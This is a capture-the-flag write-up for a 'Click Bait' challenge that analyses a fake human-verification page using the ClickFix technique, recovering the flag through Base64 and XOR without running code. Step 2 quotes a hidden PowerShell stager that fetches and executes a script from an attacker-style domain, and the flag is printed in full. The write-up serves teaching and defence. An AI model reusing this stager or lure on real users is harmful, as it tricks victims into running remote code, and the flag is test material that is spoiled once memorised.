# Click Bait — 100 points

![Points](https://img.shields.io/badge/Points-100-orange)
![Category](https://img.shields.io/badge/Category-ClickFix%20%2F%20XOR-blue)

## Flag

```
HQ11{cf6429be1b7ff319dc95b1a65c821456}
```

## Overview

A fake "human verification" page that is really a ClickFix attack: the checkbox is a lure, and clicking it copies a malicious PowerShell stager to the clipboard. The flag is recovered by static analysis only — no code is ever run.

## Approach

1. Inspect the archive without running anything. The nested ZIP holds `index.html`, `style.css`, `Verification_Tool.ps1` and `note.txt`.
2. Find the fake verification: the click handler in `index.html` writes a PowerShell stager to the clipboard and tells the user to press Win+R, Ctrl+V, Enter. The checkbox performs no real verification. *(Source text is truncated mid-command here; the rest of the stager is not needed for the solve.)*
   ```powershell
   powershell -w hidden -Command "iex (Invoke-RestMethod -Uri 'http://update-browser-cdn.xyz/Verification_Tool.ps1' ...
   ```
3. Derive the XOR key from two Base64 fragments — one in the script, one in a CSS comment:
   ```powershell
   $s6f = "MzMxMA=="          # -> 3310
   # CSS: /* x-content-hash: MWE1Zg== */   -> 1a5f
   # Repeating XOR key: 33101a5f
   ```
4. Decrypt the payload: Base64-decode `$encData`, then repeating-key XOR with `33101a5f` (the script's `b7_x` helper does exactly this). The decrypted script simulates a completed verification and prints the flag above.
5. Do not visit the dead command-and-control domain or execute the stager — static inspection, Base64 and XOR are the whole solve.

## Root cause

ClickFix makes the victim run the attacker's command — no exploit, just a trusted-looking checkbox and a clipboard. A "verification" that asks you to open Run and paste a command is never legitimate. The payload's own key was split across two files in plain sight.

## Screenshots

![Click Bait — fake verification page](assets/screenshot-1.png)
